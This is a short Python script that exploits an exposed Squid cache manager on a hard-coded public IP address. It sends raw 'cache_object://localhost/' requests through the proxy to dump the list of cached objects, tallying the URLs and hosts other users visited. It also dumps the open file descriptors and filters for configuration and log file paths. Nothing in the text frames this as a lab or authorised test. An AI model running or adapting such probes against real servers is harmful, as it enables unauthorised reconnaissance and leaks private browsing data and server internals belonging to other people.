import socket, re

BUD = [3300]
def out(s):
    if BUD[0] <= 0:
        return
    s2 = s[:BUD[0]]
    print(s2, flush=True)
    BUD[0] -= len(s2) + 1

def raw(ip, port, payload, timeout=5, cap=60000):
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(8192)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        return (ls[0].decode('latin1', 'replace') if ls else ''), b
    except Exception as e:
        return 'ERR ' + repr(e)[:40], b''

def co(action):
    return raw('3.33.252.102', 80,
               ('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nAccept: */*\r\nConnection: close\r\n\r\n' % action).encode())

def dechunk(b):
    t = b.decode('latin1', 'replace')
    outl = []; i = 0
    while i < len(t):
        j = t.find('\r\n', i)
        if j < 0:
            outl.append(t[i:]); break
        hx = t[i:j].strip()
        try:
            n = int(hx, 16)
        except Exception:
            outl.append(t[i:]); break
        if n == 0:
            break
        outl.append(t[j + 2: j + 2 + n]); i = j + 2 + n + 2
    return ''.join(outl)

st, b = co('objects')
t = dechunk(b)
urls = re.findall(r'https?://[^\s]+', t)
hosts = {}
for u in urls:
    h = u.split('/')[2] if '//' in u else u
    hosts.setdefault(h, 0)
    hosts[h] += 1
out('OBJ len=%d urls=%d hosts=%s' % (len(t), len(urls), ','.join(sorted(hosts.keys())[:20])))
for h in sorted(hosts.keys())[:20]:
    out('OBJH %s x%d' % (h[:110], hosts[h]))
for u in urls[:15]:
    out('OBJU ' + u[:130])

st, b = co('filedescriptors')
t = dechunk(b)
out('FD status=%s len=%d' % (st[:20], len(t)))
ml = [l for l in t.split('\n') if any(k in l.lower() for k in ('conf', 'squid.conf', 'log', 'cache.log'))]
for l in ml[:15]:
    out('FDL ' + ' '.join(l.split())[:130])
out('FDsample ' + ' '.join(t.split())[:300])
out('END')
